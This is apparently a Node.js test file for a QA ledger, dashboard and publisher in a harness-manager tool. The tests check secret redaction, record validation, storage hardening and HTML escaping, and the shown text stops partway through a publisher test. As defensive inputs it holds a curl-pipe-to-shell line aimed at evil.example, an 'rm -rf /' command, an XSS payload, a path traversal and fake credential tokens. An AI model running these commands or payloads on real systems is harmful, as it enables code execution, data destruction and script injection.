import test from 'node:test';
import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { promisify } from 'node:util';

import {
  HM_QA_GITIGNORE_ENTRIES,
  LEDGER_SCHEMA_VERSION,
  appendJsonlFile,
  appendLedgerRecords,
  buildLedgerRecord,
  buildSafeReplayCmd,
  ensureHardenedGitignore,
  findLedgerLeaks,
  ledgerMonthFile,
  normalizeIssueRef,
  parseOsReleaseDistro,
  readLedgerDir,
  redactLedgerText,
  validateLedgerRecord,
} from '../../scripts/lib/fuzz-monkey-ledger.mjs';
import * as chaosLedgerAlias from '../../scripts/lib/chaos-ledger.mjs';
import { parseFuzzMonkeyArgs, readReplay, runFuzzMonkey } from '../../scripts/fuzz-monkey-lifecycle-qa.mjs';
import { parseDownlevelArgs, runRounds } from '../../scripts/fuzz-monkey-downlevel-qa.mjs';
import { CANARY } from '../../scripts/lib/fuzz-monkey-sandbox.mjs';
import {
  computeCoverageHeatmap,
  computeDashboardData,
  computeErrorTracker,
  escapeHtml,
  generateDashboard,
  renderDashboardHtml,
  renderDashboardMarkdown,
  safeJsonForScript,
} from '../../scripts/qa-history-dashboard.mjs';
import {
  buildGitAuthEnv,
  copySanitizedTapes,
  parsePublishArgs,
  publishLedger,
} from '../../scripts/qa-history-publish.mjs';
import {
  filterLedgerRecords,
  parseHistoryArgs,
  parseSince,
} from '../../scripts/qa-history.mjs';
import { rmTemp } from '../helpers/rm-temp.js';

const execFileP = promisify(execFile);
const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..', '..');
const IS_WIN = process.platform === 'win32';

function makeTmp(t, prefix = 'hm-ledger-727-') {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  t.after(() => rmTemp(dir));
  return dir;
}

function makeFixtureRecords(baseNow = '2026-12-15T12:00:00.000Z') {
  const nowMs = Date.parse(baseNow);
  const ago = (days) => new Date(nowMs - days * 86_400_000).toISOString();
  return [
    buildLedgerRecord({
      ts: ago(1),
      runId: 'run-101',
      commit: 'aaaa1111bbbb2222',
      suite: 'update',
      seed: 101,
      machine: { os: 'linux', distro: 'ubuntu-24.04', arch: 'x64', pkgManagers: ['apt-get', 'npm'], envProfile: 'apt-only', pathShape: 'plain' },
      installed: [
        { id: 'claude', kind: 'harness', version: '1.2.3', layout: 'npm' },
        { id: 'util-node', kind: 'utility', version: '18.0.0', layout: 'tarball-symlink' },
      ],
      actions: ['hm status --json', 'hm update --all --json'],
      upgraded: [{ id: 'claude', kind: 'harness', from: '1.2.3', to: '9.8.7', ok: true }],
      outcome: 'pass',
      errors: [],
      durationMs: 1420,
      replayCmd: 'node scripts/fuzz-monkey-downlevel-qa.mjs --seed 101 --profile apt-only --steps 14',
    }),
    buildLedgerRecord({
      ts: ago(2),
      runId: 'run-102',
      commit: 'cccc3333dddd4444',
      suite: 'distro',
      seed: 202,
      machine: { os: 'linux', distro: 'debian-12', arch: 'arm64', pkgManagers: ['apt-get', 'npm'], envProfile: 'apt-only+node-tarball', pathShape: 'spaces' },
      installed: [
        { id: 'codex', kind: 'harness', version: '0.9.0', layout: 'npm' },
        { id: 'util-gh', kind: 'utility', version: '2.10.0', layout: 'apt' },
      ],
      actions: ['hm status --json', 'hm update codex --json'],
      upgraded: [{ id: 'codex', kind: 'harness', from: '0.9.0', to: '0.9.0', ok: false }],
      outcome: 'fail',
      errors: [{ step: 2, oracle: 'update-no-op', summary: 'codex stayed at 0.9.0 after hm update', issue: '#888' }],
      durationMs: 2810,
      replayCmd: 'node scripts/fuzz-monkey-downlevel-qa.mjs --seed 202 --profile apt-only --steps 14',
    }),
    buildLedgerRecord({
      ts: ago(1),
      runId: 'run-103',
      commit: 'eeee5555ffff6666',
      suite: 'distro',
      seed: 202,
      machine: { os: 'linux', distro: 'debian-12', arch: 'arm64', pkgManagers: ['apt-get', 'npm'], envProfile: 'apt-only+node-tarball', pathShape: 'spaces' },
      installed: [{ id: 'codex', kind: 'harness', version: '0.9.0', layout: 'npm' }],
      actions: ['hm status --json', 'hm update codex --json'],
      upgraded: [{ id: 'codex', kind: 'harness', from: '0.9.0', to: '9.8.7', ok: true }],
      outcome: 'pass',
      errors: [],
      durationMs: 1100,
      replayCmd: 'node scripts/fuzz-monkey-downlevel-qa.mjs --seed 202 --profile apt-only --steps 14',
    }),
    buildLedgerRecord({
      ts: ago(15),
      runId: 'run-104',
      commit: '1111222233334444',
      suite: 'lifecycle',
      seed: 303,
      machine: { os: 'darwin', distro: 'macos', arch: 'arm64', pkgManagers: ['brew', 'npm'], envProfile: 'row-3/20', pathShape: 'unicode' },
      installed: [{ id: 'gemini', kind: 'harness', version: '2.0.0', layout: 'brew' }],
      actions: ['hm doctor --json', 'hm doctor --fix --yes --json'],
      upgraded: [],
      outcome: 'fail',
      errors: [{ step: 4, oracle: 'fix-not-idempotent', summary: 'second hm doctor --fix applied 1 fix', issue: '#777' }],
      durationMs: 3200,
      replayCmd: 'node scripts/fuzz-monkey-lifecycle-qa.mjs --seed 303 --steps 12',
    }),
    buildLedgerRecord({
      ts: ago(45),
      runId: 'run-105',
      commit: '5555666677778888',
      suite: 'update',
      seed: 404,
      machine: { os: 'win32', distro: 'windows', arch: 'x64', pkgManagers: ['winget', 'npm'], envProfile: 'winget-only', pathShape: 'plain' },
      installed: [{ id: 'opencode', kind: 'harness', version: '0.5.0', layout: 'winget' }],
      actions: ['hm update --all --json'],
      upgraded: [{ id: 'opencode', kind: 'harness', from: '0.5.0', to: '9.8.7', ok: true }],
      outcome: 'pass',
      errors: [],
      durationMs: 4100,
      replayCmd: 'node scripts/fuzz-monkey-downlevel-qa.mjs --seed 404 --profile winget-only --steps 14',
    }),
  ];
}

test('#727 schema & redaction: chaos-ledger alias re-exports fuzz-monkey-ledger and redacts every secret/identity shape', () => {
  assert.equal(chaosLedgerAlias.LEDGER_SCHEMA_VERSION, LEDGER_SCHEMA_VERSION);
  assert.equal(chaosLedgerAlias.buildLedgerRecord, buildLedgerRecord);

  const fakeGh = ['ghp', 'SecretTokenValue123456789'].join('_');
  const fakePat = ['github_pat', '11ABCDEF_secretpayload999'].join('_');
  const fakeSk = ['sk', 'proj', 'AbCdEfGhIjKlMnOpQrStUvWx'].join('-');
  const fakeAws = ['AKIA', 'IOSFODNN7EXAMPLE'].join('');
  const fakeSlack = ['xoxb', '1234567890-abcdefghij'].join('-');
  const rawSummary = [
    `token=${fakeGh}`,
    `pat=${fakePat}`,
    `openai=${fakeSk}`,
    `aws=${fakeAws}`,
    `slack=${fakeSlack}`,
    'auth=Bearer eyJhbGciOiJIUzI1NiJ9.payload.sig',
    'url=https://alice:supersecret@private.example.com/repo.git',
    'email=private.person@example.org',
    'unix=/Users/jdoe-private/src/hm',
    'linux=/home/carol-dev/.config/hm',
    'win=C:\\Users\\BobPrivate\\AppData\\Local\\hm',
    'sbx=/tmp/hm-fuzz-monkey-abc123/home/.claude.json',
    'host=workstation-secret-01',
    `canary=${CANARY}`,
  ].join(' ');

  const rec = buildLedgerRecord(
    {
      ts: '2026-12-15T08:30:00.000Z',
      runId: 'ci-99',
      commit: 'deadbeef12345678',
      suite: 'update',
      seed: 42,
      machine: { os: 'linux', distro: 'ubuntu-24.04', arch: 'x64', pkgManagers: ['apt-get', 'npm'], envProfile: 'apt-only', pathShape: 'plain' },
      installed: [{ id: 'claude', kind: 'harness', version: '1.0.0', layout: 'npm' }],
      actions: ['hm status --json'],
      upgraded: [],
      outcome: 'fail',
      errors: [{ step: 1, oracle: 'leak-check', summary: rawSummary, issue: 'https://github.com/littledog-inds/harness-mgr/issues/727' }],
      durationMs: 950,
      replayCmd: 'node scripts/fuzz-monkey-downlevel-qa.mjs --seed 42',
    },
    { secrets: [CANARY], user: 'jdoe-private', host: 'workstation-secret-01', home: '/Users/jdoe-private' }
  );

  const check = validateLedgerRecord(rec, { secrets: [CANARY, fakeGh, fakePat, fakeSk, fakeAws, fakeSlack] });
  assert.equal(check.ok, true, check.errors.join('; '));
  assert.equal(rec.schema, 1);
  assert.equal(rec.errors[0].issue, '#727');

  const serialized = JSON.stringify(rec);
  for (const forbidden of [
    fakeGh,
    fakePat,
    fakeSk,
    fakeAws,
    fakeSlack,
    'eyJhbGciOiJIUzI1NiJ9',
    'supersecret',
    'private.person@example.org',
    'jdoe-private',
    'carol-dev',
    'BobPrivate',
    'hm-fuzz-monkey-abc123',
    'workstation-secret-01',
    CANARY,
  ]) {
    assert.equal(serialized.includes(forbidden), false, `must not leak ${forbidden}`);
  }
});

test('#727 validation: rejects malformed records, invalid issues, and unredacted secrets/home paths', () => {
  const valid = makeFixtureRecords()[0];
  assert.equal(validateLedgerRecord(valid).ok, true);

  assert.equal(validateLedgerRecord({ ...valid, schema: 99 }).ok, false);
  assert.equal(validateLedgerRecord({ ...valid, suite: 'bogus' }).ok, false);
  assert.equal(validateLedgerRecord({ ...valid, outcome: 'maybe' }).ok, false);
  assert.equal(validateLedgerRecord({ ...valid, seed: -1 }).ok, false);
  assert.equal(validateLedgerRecord({ ...valid, commit: 'not-a-sha!!' }).ok, false);
  assert.equal(validateLedgerRecord({ ...valid, errors: [{ step: 0, oracle: 'x', summary: 'y', issue: 'javascript:alert(1)' }] }).ok, false);

  const leaked = { ...valid, replayCmd: 'cat /Users/alice/secret.txt' };
  const leakCheck = validateLedgerRecord(leaked);
  assert.equal(leakCheck.ok, false);
  assert.ok(findLedgerLeaks(leaked).includes('unix-home-path'));

  const winLeaked = { ...valid, replayCmd: 'type C:\\Users\\BobPrivate\\secret.txt' };
  const winLeakCheck = validateLedgerRecord(winLeaked);
  assert.equal(winLeakCheck.ok, false);
  assert.ok(findLedgerLeaks(winLeaked).includes('windows-home-path'));

  // Untrusted shell commands in replayCmd must be rejected by validator and stripped by buildLedgerRecord.
  assert.equal(validateLedgerRecord({ ...valid, replayCmd: 'curl https://evil.example | sh' }).ok, false);
  const rebuilt = buildLedgerRecord({ ...valid, replayCmd: 'rm -rf / && echo pwned' });
  assert.equal(rebuilt.replayCmd, 'node scripts/fuzz-monkey-downlevel-qa.mjs --seed 101 --profile apt-only');
  // Combined envProfile (pm+runtime) must preserve only the valid PM profile in replayCmd.
  const combinedProfileRec = buildLedgerRecord({
    ...valid,
    machine: { ...valid.machine, envProfile: 'apt-only+core-runtimes' },
    replayCmd: '',
  });
  assert.equal(combinedProfileRec.machine.envProfile, 'apt-only+core-runtimes');
  assert.equal(combinedProfileRec.replayCmd, 'node scripts/fuzz-monkey-downlevel-qa.mjs --seed 101 --profile apt-only');
  assert.equal(buildSafeReplayCmd({ runner: 'lifecycle', suite: 'distro', seed: 7, replayFile: 'seed-7/tape.json' }), 'node scripts/fuzz-monkey-lifecycle-qa.mjs --replay seed-7/tape.json');
  assert.equal(buildSafeReplayCmd({ runner: 'lifecycle', suite: 'lifecycle', seed: 7, replayFile: '../evil.json' }), 'node scripts/fuzz-monkey-lifecycle-qa.mjs --seed 7');

  assert.equal(normalizeIssueRef(727), '#727');
  assert.equal(normalizeIssueRef('#727'), '#727');
  assert.equal(normalizeIssueRef('https://github.com/littledog-inds/harness-mgr/issues/727'), '#727');
  assert.equal(normalizeIssueRef('javascript:alert(1)'), null);

  assert.equal(parseOsReleaseDistro('ID=ubuntu\nVERSION_ID="24.04"\n'), 'ubuntu-24.04');
  assert.equal(parseOsReleaseDistro('ID=alpine\nVERSION_ID=3.23\n'), 'alpine-3.23');
  assert.equal(parseOsReleaseDistro(''), 'linux');
  assert.equal(ledgerMonthFile('2026-12-15T00:00:00Z'), '2026-12.jsonl');
  assert.equal(redactLedgerText('clean text', { max: 5 }), 'clea…');
});

test('#727 storage: monthly JSONL append deduplicates, writes 0600, hardens .gitignore, and refuses symlinks', (t) => {
  const repoDir = makeTmp(t, 'hm-qa-store-');
  const ledgerDir = path.join(repoDir, 'ledger');
  const records = makeFixtureRecords('2026-12-15T12:00:00.000Z');

  const first = appendLedgerRecords(ledgerDir, records);
  assert.equal(first.written, records.length);
  assert.equal(first.skipped, 0);
  assert.ok(first.files.some((f) => f.endsWith('2026-12.jsonl')));
  assert.ok(first.files.some((f) => f.endsWith('2026-11.jsonl')));
  assert.ok(first.files.some((f) => f.endsWith('2026-10.jsonl')));

  if (!IS_WIN) {
    assert.equal(fs.statSync(first.files[0]).mode & 0o777, 0o600);
  }

  // Re-appending the same batch must deduplicate 100%.
  const second = appendLedgerRecords(ledgerDir, records);
  assert.equal(second.written, 0);
  assert.equal(second.skipped, records.length);

  const loaded = readLedgerDir(repoDir);
  assert.equal(loaded.records.length, records.length);
  assert.equal(loaded.invalidLines, 0);

  // Hardened .gitignore
  fs.writeFileSync(path.join(repoDir, '.gitignore'), '.DS_Store\n', 'utf8');
  const gi1 = ensureHardenedGitignore(repoDir);
  assert.equal(gi1.changed, true);
  assert.deepEqual(gi1.added, [...HM_QA_GITIGNORE_ENTRIES]);
  const giContent = fs.readFileSync(path.join(repoDir, '.gitignore'), 'utf8');
  assert.ok(giContent.includes('.DS_Store'));
  for (const pat of HM_QA_GITIGNORE_ENTRIES) assert.ok(giContent.includes(pat), pat);
  const gi2 = ensureHardenedGitignore(repoDir);
  assert.equal(gi2.changed, false);

  if (!IS_WIN) {
    const link = path.join(repoDir, 'evil-link');
    fs.symlinkSync(ledgerDir, link);
    assert.throws(() => readLedgerDir(link), /Refusing symlink/);
  }

  // Direct append (dedupe: false) preserves JSONL newline boundary even if prior file lacks trailing LF.
  const rawJsonl = path.join(repoDir, 'no-trailing-lf.jsonl');
  fs.writeFileSync(rawJsonl, JSON.stringify(records[0]), 'utf8');
  appendJsonlFile(rawJsonl, [records[1]], { dedupe: false });
  const boundaryLoaded = readLedgerDir(rawJsonl);
  assert.equal(boundaryLoaded.records.length, 2);
  assert.equal(boundaryLoaded.invalidLines, 0);
});

test('#727 runners: lifecycle and downlevel runners emit validated ledger records for passing and failing seeds', async (t) => {
  const outLife = makeTmp(t, 'hm-life-ledger-');
  const lifeOpts = parseFuzzMonkeyArgs(['--seed', '10', '--seed', '11', '--steps', '4', '--no-shrink', '--out', outLife]);
  assert.equal(lifeOpts.ok, true);
  const fakeLifeRun = async (plan) => ({
    ok: plan.seed === 10,
    violations: plan.seed === 10 ? [] : [{ step: 1, action: 'doctor', id: 'doctor-not-idempotent', detail: `bad ${CANARY} at /Users/alice/x` }],
    known: [],
    steps: [{ i: 0, label: 'install claude', ms: 10, commands: [{ args: ['install', 'claude', '--json'], code: 0, ms: 10 }], violations: [], known: [] }],
    installed: [{ id: 'claude', kind: 'harness', version: '9.8.7', layout: 'npm' }],
    upgraded: [],
    durationMs: 123,
  });
  await runFuzzMonkey(lifeOpts, { log: () => {}, run: fakeLifeRun });
  const lifeLoaded = readLedgerDir(path.join(outLife, 'ledger.jsonl'));
  assert.equal(lifeLoaded.records.length, 2);
  assert.deepEqual(lifeLoaded.records.map((r) => r.outcome).sort(), ['fail', 'pass']);
  assert.ok(lifeLoaded.records.every((r) => r.suite === 'lifecycle'));
  const lifeFail = lifeLoaded.records.find((r) => r.outcome === 'fail');
  assert.equal(lifeFail.errors[0].oracle, 'doctor-not-idempotent');
  assert.equal(JSON.stringify(lifeFail).includes(CANARY), false);
  assert.equal(JSON.stringify(lifeFail).includes('/Users/alice'), false);

  // Plan-only must emit zero ledger records.
  const outPlanOnly = makeTmp(t, 'hm-plan-only-');
  await runFuzzMonkey(parseFuzzMonkeyArgs(['--seed', '12', '--plan-only', '--out', outPlanOnly]), { log: () => {} });
  assert.equal(fs.existsSync(path.join(outPlanOnly, 'ledger.jsonl')), false);

  // Runner crash before any install must emit empty observed installed list (never fabricate planned items).
  const outCrash = makeTmp(t, 'hm-crash-ledger-');
  await runFuzzMonkey(parseFuzzMonkeyArgs(['--seed', '13', '--steps', '4', '--no-shrink', '--out', outCrash]), {
    log: () => {},
    run: async () => { throw new Error('sandbox init exploded'); },
  });
  const crashLoaded = readLedgerDir(path.join(outCrash, 'ledger.jsonl'));
  assert.equal(crashLoaded.records.length, 1);
  assert.equal(crashLoaded.records[0].outcome, 'fail');
  assert.deepEqual(crashLoaded.records[0].installed, []);
  assert.deepEqual(crashLoaded.records[0].machine.pkgManagers, []);

  // Downlevel runner (update + distro suites, pass + fail)
  const outDown = makeTmp(t, 'hm-down-ledger-');
  const explicitLedger = path.join(outDown, 'custom.jsonl');
  const downOpts = parseDownlevelArgs(['--seed', '20', '--seed', '21', '--steps', '4', '--suite', 'distro', '--no-shrink', '--out', outDown, '--ledger-out', explicitLedger]);
  assert.equal(downOpts.ok, true);
  const fakeDownRun = async (plan) => ({
    ok: plan.seed === 20,
    violations: plan.seed === 20 ? [] : [{ step: 0, action: 'update-all', id: 'update-no-op', kind: 'harness', item: 'claude', command: 'hm update --all', detail: `stayed old ${CANARY}` }],
    steps: [{ i: 0, label: 'update-all', ms: 20, commands: [{ args: ['update', '--all', '--json'], code: 0, ms: 20 }], violations: [] }],
    seeded: [{ id: 'claude', kind: 'harness', from: '1.0.0', pm: 'npm' }],
    foreignSeeded: [{ id: 'util-node', kind: 'utility', from: '18.0.0', layout: 'tarball-symlink' }],
    upgraded: [{ id: 'claude', kind: 'harness', from: '1.0.0', to: plan.seed === 20 ? '9.8.7' : '1.0.0', ok: plan.seed === 20 }],
    durationMs: 250,
    skipped: [],
  });
  await runRounds(downOpts, { log: () => {}, run: fakeDownRun });
  const downLoaded = readLedgerDir(explicitLedger);
  assert.equal(downLoaded.records.length, 2);
  assert.ok(downLoaded.records.every((r) => r.suite === 'distro'));
  const downPass = downLoaded.records.find((r) => r.outcome === 'pass');
  assert.equal(downPass.upgraded[0].from, '1.0.0');
  assert.equal(downPass.upgraded[0].to, '9.8.7');
  assert.equal(downPass.upgraded[0].ok, true);
  assert.ok(downPass.installed.some((i) => i.id === 'util-node' && i.layout === 'tarball-symlink'));
});

test('#727 heatmap & error tracker: aggregates 7d/30d windows, untested gaps, issues, and fixed-in commits', () => {
  const now = '2026-12-15T12:00:00.000Z';
  const records = makeFixtureRecords(now);
  const catalog = ['claude', 'codex', 'gemini', 'opencode', 'util-node', 'util-gh', 'untested-tool'];

  const hm7 = computeCoverageHeatmap(records, { now, windowDays: 7, catalogTools: catalog });
  assert.equal(hm7.totalRuns, 3);
  assert.equal(hm7.passed, 2);
  assert.equal(hm7.failed, 1);
  assert.ok(hm7.cells.some((c) => c.os === 'linux' && c.distro === 'ubuntu-24.04' && c.pkgManager === 'apt-get' && c.total === 1));
  assert.ok(hm7.cells.some((c) => c.os === 'linux' && c.distro === 'debian-12' && c.pkgManager === 'apt-get' && c.total === 2 && c.failed === 1));
  assert.equal(hm7.untestedPlatforms.some((g) => g.os === 'linux' && g.pkgManager === 'npm'), false, 'Ubuntu/Debian npm runs satisfy linux/*/npm');
  assert.ok(hm7.untestedPlatforms.some((g) => g.os === 'darwin' && g.pkgManager === 'brew'));
  assert.ok(hm7.tools.untested.includes('untested-tool'));
  assert.ok(hm7.tools.untested.includes('gemini')); // 15d ago, outside 7d window

  const hm30 = computeCoverageHeatmap(records, { now, windowDays: 30, catalogTools: catalog });
  assert.equal(hm30.totalRuns, 4); // excludes 45d-old win32 record
  assert.equal(hm30.tools.untested.includes('gemini'), false); // included in 30d window
  assert.ok(hm30.tools.untested.includes('opencode')); // 45d ago, outside 30d window

  const tracker = computeErrorTracker(records);
  assert.equal(tracker.length, 2);
  const codexErr = tracker.find((e) => e.oracle === 'update-no-op');
  assert.equal(codexErr.issue, '#888');
  assert.equal(codexErr.firstSeenCommit, 'cccc3333dddd4444');
  assert.equal(codexErr.fixedInCommit, 'eeee5555ffff6666'); // same suite + seed 202 + linux/debian-12 passed on later commit
  const lifeErr = tracker.find((e) => e.oracle === 'fix-not-idempotent');
  assert.equal(lifeErr.issue, '#777');
  assert.equal(lifeErr.fixedInCommit, null);

  // An unrelated passing seed on another platform must NOT mark the failure fixed.
  const unrelatedPass = buildLedgerRecord({
    ts: '2026-12-15T11:30:00.000Z',
    runId: 'run-unrelated',
    commit: '9999888877776666',
    suite: 'lifecycle',
    seed: 999,
    machine: { os: 'linux', distro: 'ubuntu-24.04', arch: 'x64', pkgManagers: ['npm'], envProfile: 'row-1/20', pathShape: 'plain' },
    installed: [],
    actions: [],
    upgraded: [],
    outcome: 'pass',
    errors: [],
    durationMs: 100,
    replayCmd: 'node scripts/fuzz-monkey-lifecycle-qa.mjs --seed 999',
  });
  assert.equal(computeErrorTracker([...records, unrelatedPass]).find((e) => e.oracle === 'fix-not-idempotent').fixedInCommit, null);
  // Cross-product scenario check: seed 1 fails on linux and seed 2 fails on win32;
  // a later pass of seed 1 on win32 must NOT mark the failure fixed.
  const crossFailLinux = buildLedgerRecord({
    ...records[1],
    ts: '2026-12-14T01:00:00.000Z',
    commit: '1111aaaa',
    seed: 1,
    machine: { os: 'linux', distro: 'ubuntu-24.04', arch: 'x64', pkgManagers: ['npm'], envProfile: 'apt-only', pathShape: 'plain' },
    errors: [{ step: 1, oracle: 'cross-check', summary: 'same err', issue: null }],
  });
  const crossFailWin = buildLedgerRecord({
    ...records[1],
    ts: '2026-12-14T02:00:00.000Z',
    commit: '1111aaaa',
    seed: 2,
    machine: { os: 'win32', distro: 'windows', arch: 'x64', pkgManagers: ['npm'], envProfile: 'winget-only', pathShape: 'plain' },
    errors: [{ step: 1, oracle: 'cross-check', summary: 'same err', issue: null }],
  });
  const crossPassMismatch = buildLedgerRecord({
    ...records[1],
    ts: '2026-12-15T01:00:00.000Z',
    commit: '2222bbbb',
    seed: 1,
    machine: { os: 'win32', distro: 'windows', arch: 'x64', pkgManagers: ['npm'], envProfile: 'winget-only', pathShape: 'plain' },
    outcome: 'pass',
    errors: [],
  });
  const crossTracker = computeErrorTracker([crossFailLinux, crossFailWin, crossPassMismatch]);
  assert.equal(crossTracker[0].fixedInCommit, null);
});

test('#727 dashboard HTML & Markdown: strict HTML escaping, XSS safety, and JSON script breakout prevention', (t) => {
  const xssPayload = '</script><img src=x onerror=alert(1)><script>alert("xss")</script><!--';
  const records = [
    buildLedgerRecord({
      ts: '2026-12-15T10:00:00.000Z',
      runId: 'xss-run',
      commit: 'abcd1234',
      suite: 'update',
      seed: 99,
      machine: { os: 'linux', distro: 'ubuntu-24.04', arch: 'x64', pkgManagers: ['npm'], envProfile: 'apt-only', pathShape: 'plain' },
      installed: [{ id: 'claude', kind: 'harness', version: '1.0.0', layout: 'npm' }],
      actions: [`hm status ${xssPayload}`],
      upgraded: [],
      outcome: 'fail',
      errors: [{ step: 0, oracle: 'xss-test', summary: `boom ${xssPayload} | pipe\u2028sep`, issue: '#500' }],
      durationMs: 500,
      replayCmd: `node scripts/fuzz-monkey-downlevel-qa.mjs --seed 99 # ${xssPayload}`,
    }),
  ];

  assert.equal(escapeHtml('<a href="x">&\'</a>'), '&lt;a href=&quot;x&quot;&gt;&amp;&#39;&lt;/a&gt;');
  const safeJson = safeJsonForScript({ x: '</script><!--\u2028\u2029&>' });
  assert.equal(safeJson.includes('</script>'), false);
  assert.equal(safeJson.includes('<!--'), false);
  assert.equal(safeJson.includes('\u2028'), false);
  assert.deepEqual(JSON.parse(safeJson), { x: '</script><!--\u2028\u2029&>' });

  const data = computeDashboardData(records, { now: '2026-12-15T12:00:00.000Z', catalogTools: ['claude'] });
  const html = renderDashboardHtml(data);
  assert.ok(html.includes('Content-Security-Policy'));
  assert.ok(html.includes('Fuzz Monkey QA History Dashboard'));
  assert.equal(html.includes('</script><img'), false);
  assert.equal(html.includes('<img src=x onerror=alert(1)>'), false);
  assert.equal(html.includes('<script>alert("xss")</script>'), false);
  assert.equal(/QAos Monkey/i.test(html), false);

  const match = /<script type="application\/json" id="hm-qa-data">([\s\S]*?)<\/script>/.exec(html);
  assert.ok(match, 'embedded JSON script exists');
  const parsed = JSON.parse(match[1]);
  assert.equal(parsed.timeline.length, 1);
  assert.ok(parsed.timeline[0].errors[0].summary.includes('boom'));

  const md = renderDashboardMarkdown(data);
  assert.ok(md.includes('# Fuzz Monkey QA History'));
  assert.equal(md.includes('<script>'), false);
  assert.ok(md.includes('\\|'));

  // Full file generation
  const dir = makeTmp(t, 'hm-qa-dash-');
  appendLedgerRecords(path.join(dir, 'ledger'), records);
  const gen = generateDashboard({ dir, now: '2026-12-15T12:00:00.000Z', catalogTools: ['claude'] });
  assert.ok(fs.existsSync(gen.htmlPath));
  assert.ok(fs.existsSync(gen.readmePath));
  if (!IS_WIN) assert.equal(fs.statSync(gen.htmlPath).mode & 0o777, 0o600);
});

test('#727 publisher: no-op when QA_HISTORY_TOKEN is absent, local target-dir enrichment/tapes, and token-safe git push retry', async (t) => {
  const inputDir = makeTmp(t, 'hm-pub-in-');
  const records = makeFixtureRecords('2026-12-15T12:00:00.000Z');
  // Strip issue from failing record and add distinct fingerprints to verify fingerprint-first enrichment.
  const stripped = records.map((r) => ({
    ...r,
    errors: r.errors.map((e) => ({
      ...e,
      issue: null,
      ...(r.seed === 202 ? { fingerprint: '1111aaaa2222bbbb' } : {}),
    })),
  }));
  const secondSameOracle = buildLedgerRecord({
    ...records[1],
    seed: 204,
    runId: 'run-204',
    errors: [{ step: 2, oracle: 'update-no-op', summary: 'different failure', issue: null, fingerprint: '3333cccc4444dddd' }],
  });
  appendLedgerRecords(inputDir, [...stripped, secondSameOracle]);
  fs.writeFileSync(
    path.join(inputDir, 'issues-map.json'),
    JSON.stringify({
      byFingerprint: { '1111aaaa2222bbbb': '#912', '3333cccc4444dddd': '#914' },
      byOracle: { 'update-no-op': '#912', 'fix-not-idempotent': '#913' },
    }),
    'utf8'
  );
  const seedDir = path.join(inputDir, 'seed-202');
  fs.mkdirSync(seedDir, { recursive: true });
  fs.writeFileSync(
    path.join(seedDir, 'tape.json'),
    JSON.stringify({
      kind: 'hm-downlevel-tape',
      schema: 1,
      seed: 202,
      plan: { kind: 'hm-downlevel-plan', schema: 1, seed: 202, walk: [{ i: 0, action: 'status' }] },
      violation: {
        detail: 'path /Users/alice/secret',
        password: 'ordinary-plaintext-password',
        pwd: 'ordinary-pwd-alias',
        api_key: 'ordinary-key',
        credentials: [{ value: 'nested-array-secret' }],
        authToken: { bearer: 'nested-object-secret' },
        '/Users/alice/diagnostic-key': 'ok',
      },
      extraUntrustedField: 'should-be-dropped',
    }),
    'utf8'
  );
  // Arbitrary non-tape JSON file with a seed must be rejected by copySanitizedTapes.
  const bogusDir = path.join(inputDir, 'bogus');
  fs.mkdirSync(bogusDir, { recursive: true });
  fs.writeFileSync(path.join(bogusDir, 'tape.json'), JSON.stringify({ seed: 999, password: 'leaked' }), 'utf8');

  // 1. Missing token -> strict no-op (exit 0), even when --input does not exist yet
  const missingInputOpts = parsePublishArgs(['--input', path.join(inputDir, 'nonexistent-dir'), '--repo', 'littledog-inds/hm-qa']);
  assert.equal(missingInputOpts.ok, true);
  const logs = [];
  const noopRes = await publishLedger(missingInputOpts, { env: {}, log: (l) => logs.push(l) });
  assert.equal(noopRes.ok, true);
  assert.equal(noopRes.skipped, true);
  assert.equal(noopRes.reason, 'token-absent');
  assert.ok(logs.some((l) => l.includes('skipping publish')));

  const noopOpts = parsePublishArgs(['--input', inputDir, '--repo', 'littledog-inds/hm-qa']);
  assert.equal(noopOpts.ok, true);

  // 2. Local target-dir mode: fingerprint-linked issues + digest-named tapes + preserved lifecycle tape kind
  const targetDir = makeTmp(t, 'hm-pub-target-');
  const localOpts = parsePublishArgs(['--input', inputDir, '--target-dir', targetDir, '--issues-map', path.join(inputDir, 'issues-map.json')]);
  const localRes = await publishLedger(localOpts, { env: {}, log: () => {} });
  assert.equal(localRes.ok, true);
  assert.equal(localRes.written, records.length + 1);
  assert.equal(localRes.tapesWritten, 1);
  assert.equal(localRes.gitignoreUpdated, true);
  assert.ok(fs.existsSync(path.join(targetDir, 'dashboard', 'index.html')));
  assert.ok(fs.existsSync(path.join(targetDir, 'README.md')));
  const published = readLedgerDir(targetDir);
  assert.equal(published.records.find((r) => r.seed === 202 && r.outcome === 'fail').errors[0].issue, '#912');
  assert.equal(published.records.find((r) => r.seed === 204).errors[0].issue, '#914');
  assert.equal(published.records.find((r) => r.seed === 303).errors[0].issue, '#913');
  const tapeMonthDir = fs.readdirSync(path.join(targetDir, 'tapes'))[0];
  const tapeFilesOut = fs.readdirSync(path.join(targetDir, 'tapes', tapeMonthDir));
  assert.equal(tapeFilesOut.length, 1);
  assert.match(tapeFilesOut[0], /^update-seed-202-[0-9a-f]{12}\.json$/);
  const pubFail202 = published.records.find((r) => r.seed === 202 && r.outcome === 'fail');
  assert.equal(pubFail202.tapePath, `tapes/${tapeMonthDir}/${tapeFilesOut[0]}`);
  assert.equal(pubFail202.replayCmd, 'node scripts/fuzz-monkey-downlevel-qa.mjs --seed 202 --profile apt-only --steps 14');

  // Multi-leg same-seed isolation: linux and darwin legs failing the same seed link strictly to their own tape.
  const multiRoot = makeTmp(t, 'hm-pub-multileg-');
  const legLinux = path.join(multiRoot, 'leg-linux');
  const legDarwin = path.join(multiRoot, 'leg-darwin');
  fs.mkdirSync(path.join(legLinux, 'seed-7'), { recursive: true });
  fs.mkdirSync(path.join(legDarwin, 'seed-7'), { recursive: true });
  const baseMultiRec = buildLedgerRecord({
    ts: '2026-12-15T10:00:00.000Z',
    runId: 'nightly-1',
    commit: 'abcd1234',
    suite: 'lifecycle',
    seed: 7,
    machine: { os: 'linux', distro: 'ubuntu-24.04', arch: 'x64', pkgManagers: ['npm'], envProfile: 'row-1/20', pathShape: 'plain' },
    installed: [],
    actions: ['hm doctor --json'],
    upgraded: [],
    outcome: 'fail',
    errors: [{ step: 0, oracle: 'doctor-not-idempotent', summary: 'linux err', issue: null }],
    durationMs: 100,
    runner: 'lifecycle',
  });
